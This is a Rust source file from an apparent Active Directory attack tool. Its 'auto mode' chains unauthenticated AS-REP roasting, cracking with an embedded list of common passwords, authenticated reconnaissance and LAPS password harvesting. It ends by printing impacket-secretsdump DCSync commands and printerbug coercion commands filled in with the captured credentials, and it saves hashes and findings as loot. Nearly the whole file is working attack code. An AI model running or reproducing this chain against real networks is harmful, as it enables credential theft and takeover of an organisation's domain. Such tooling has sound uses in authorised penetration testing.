mod hash;
use hash::verify_asrep_hash;

/// Hard cap on auto-mode rounds to prevent infinite escalation loops.
pub const MAX_ROUNDS: u32 = 10;

use crate::{args::Args, creds, exec, output, recon};

pub async fn run_auto_mode(
    args: &Args,
    creds: &mut Vec<crate::creds::Credential>,
) -> anyhow::Result<()> {
    let out = output::Output::new_with_color(false, args.no_color);
    let dc = match &args.dc {
        Some(dc) => dc.clone(),
        None => {
            out.err("--dc required for --auto mode");
            std::process::exit(1);
        }
    };
    let domain = match &args.domain {
        Some(d) => d.clone(),
        None => {
            out.err("--domain required for --auto mode");
            std::process::exit(1);
        }
    };

    out.section("AUTO MODE - autonomous scan/exploit/re-scan loop");
    out.info(&format!("Target: {} ({})", domain, dc));
    out.info("Chain: AS-REP -> crack -> L3 recon -> takeover -> re-scan with new creds");

    let mut round = 0u32;
    let max_rounds = MAX_ROUNDS;
    let mut da_found = false;
    let mut all_findings: Vec<String> = Vec::new();

    // Mini wordlist for quick AS-REP crack (most common AD passwords)
    const QUICK_WORDLIST: &[&str] = &[
        "Password1",
        "Password123",
        "Welcome1",
        "Welcome123",
        "P@ssw0rd",
        "P@ssword1",
        "Admin123!",
        "Admin@123",
        "Summer2024!",
        "Winter2024!",
        "Spring2024!",
        "Fall2024!",
        "January1!",
        "Company123!",
        "Company@123",
        "Passw0rd",
        "Passw0rd1",
        "123456789",
        "qwerty123",
        "letmein1",
        "Monkey123",
        "Dragon123",
        "Master123",
        "Shadow123",
        "Superman1",
        "batman123",
        "football1",
        "baseball1",
        "password1",
        "password123",
    ];

    loop {
        round += 1;
        if round > max_rounds {
            out.warn(&format!("Max rounds ({}) reached - stopping", max_rounds));
            break;
        }

        out.section(&format!(
            "Round {} - {} cred set(s) available",
            round,
            creds.len()
        ));

        // --- Step 1: L1 unauthenticated (round 1 only) ---
        if round == 1 {
            out.info("L1: AS-REP roasting without credentials...");
            let mut l1_args = args.clone();
            l1_args.level = 1;
            if let Ok(result) = recon::run(&l1_args, &[]).await {
                if !result.asrep_hashes.is_empty() {
                    out.critical(&format!(
                        "AS-REP hashes captured (unauthenticated): {} hash(es)",
                        result.asrep_hashes.len()
                    ));
                    // Try to crack with quick wordlist - break after first hash is processed
                    #[allow(clippy::never_loop)]
                    for hash in &result.asrep_hashes {
                        for word in QUICK_WORDLIST {
                            if verify_asrep_hash(hash, word) {
                                // Extract username from hash ($krb5asrep$23$<user>@...)
                                let username = hash
                                    .split('$')
                                    .nth(3)
                                    .and_then(|u| u.split('@').next())
                                    .unwrap_or("unknown");
                                out.critical(&format!("CRACKED: {}:{}", username, word));
                                all_findings.push(format!("AS-REP crack: {}:{}", username, word));
                                creds.push(crate::creds::Credential::new(username, *word));
                            }
                        }
                        // Always save hashes for offline crack
                        if let Ok(p) = exec::loot_path(args.output.as_deref(), "auto_asrep.txt") {
                            let _ = std::fs::write(&p, result.asrep_hashes.join("\n"));
                            out.info(&format!(
                                "AS-REP hashes -> {}  (run hashcat -m 18200 externally)",
                                p.display()
                            ));
                        }
                        break;
                    }
                }
            }
        }

        if creds.is_empty() {
            out.warn("No credentials yet - waiting for AS-REP crack or provide -u/-p to seed");
            break;
        }

        // --- Step 2: L3 scan with all current creds ---
        let mut new_creds_found = false;

        for cred in creds.clone().iter().filter(|cred| cred.applies_to(&dc)) {
            if cred.cred_type == creds::CredType::Local {
                out.info(&format!(
                    "Local credential for {} kept for host-specific use",
                    cred.host_binding.as_deref().unwrap_or("?")
                ));
                continue;
            }
            out.info(&format!("L3 scan as {}...", cred.username));
            let mut scan_args = args.clone();
            scan_args.level = 3;
            let result = match recon::run(&scan_args, std::slice::from_ref(cred)).await {
                Ok(r) => r,
                Err(e) => {
                    out.warn(&format!("Scan as {} failed: {}", cred.username, e));
                    continue;
                }
            };

            // Check if this account is Domain Admin
            let is_da = result
                .users
                .iter()
                .find(|u| u.sam_account_name.eq_ignore_ascii_case(&cred.username))
                .map(|u| {
                    u.member_of
                        .iter()
                        .any(|g| g.to_lowercase().contains("domain admins"))
                })
                .unwrap_or(false);

            if is_da {
                out.critical(&format!(
                    "DOMAIN ADMIN: {} - running DCSync dump command:",
                    cred.username
                ));
                out.critical(&format!(
                    "  impacket-secretsdump '{}\\{}:{}@{}' -just-dc-ntlm -outputfile auto_dcsync",
                    domain, cred.username, cred.password, dc
                ));
                all_findings.push(format!("DA: {}:{}", cred.username, cred.password));
                da_found = true;
            }

            // LAPS passwords -> new local admin creds
            for entry in &result.laps_readable {
                // Format: "COMPUTER: LocalAdmin / <password>"
                if let Some((host, pass)) = entry.split_once(':') {
                    let pass = pass.trim().trim_start_matches("LocalAdmin / ");
                    out.critical(&format!("LAPS: {} -> Administrator:{}", host.trim(), pass));
                    all_findings.push(format!("LAPS {}:Administrator:{}", host.trim(), pass));
                    let local = crate::creds::Credential::local("Administrator", pass, host.trim());
                    if !creds.iter().any(|existing| {
                        existing.cred_type == local.cred_type
                            && existing.host_binding == local.host_binding
                            && existing.username == local.username
                            && existing.password == local.password
                    }) {
                        new_creds_found = true;
                        creds.push(local);
                    }
                }
            }

            // GPP cleartext passwords
            // (would appear in output - scan result doesn't carry them directly yet)

            // DCSync rights -> dump attempt
            if !result.dcsync_rights.is_empty() {
                out.critical(&format!("{} has DCSync rights - command:", cred.username));
                out.critical(&format!(
                    "  impacket-secretsdump '{}\\{}:{}@{}' -just-dc-ntlm -outputfile auto_dcsync",
                    domain, cred.username, cred.password, dc
                ));
                all_findings.push(format!("DCSync: {}:{}", cred.username, cred.password));
            }

            // Unconstrained delegation -> recommend coercion
            if !result.unconstrained_deleg.is_empty() {
                out.critical(&format!(
                    "Unconstrained delegation found - coerce auth to {:?} to capture TGT",
                    result
                        .unconstrained_deleg
                        .iter()
                        .map(|d| &d.sam_account_name)
                        .collect::<Vec<_>>()
                ));
                out.info(&format!(
                    "  printerbug.py '{}\\{}:{}' {} <deleg_host>",
                    domain, cred.username, cred.password, dc
                ));
            }
        }

        // --- Step 3: Check termination conditions ---
        if da_found {
            out.critical("Domain Admin obtained - auto mode complete");
            break;
        }

        if !new_creds_found {
            out.info("No new credentials found in this round - stopping");
            break;
        }
    }

    // Final summary
    out.section("AUTO MODE - Summary");
    if all_findings.is_empty() {
        out.info("No account takeovers achieved automatically");
        out.info("Next steps:");
        out.info("  1. Run hashcat against auto_asrep.txt / auto_tgs.txt");
        out.info("  2. Try password spray: --exploit spray");
        out.info("  3. Check BloodHound for path: -L 4 --bloodhound");
    } else {
        out.critical(&format!("{} finding(s):", all_findings.len()));
        for f in &all_findings {
            out.critical(&format!("  {}", f));
        }
        if let Ok(p) = exec::loot_path(args.output.as_deref(), "auto_findings.txt") {
            let _ = std::fs::write(&p, all_findings.join("\n"));
            out.ok(&format!("All findings -> {}", p.display()));
        }
    }

    Ok(())
}
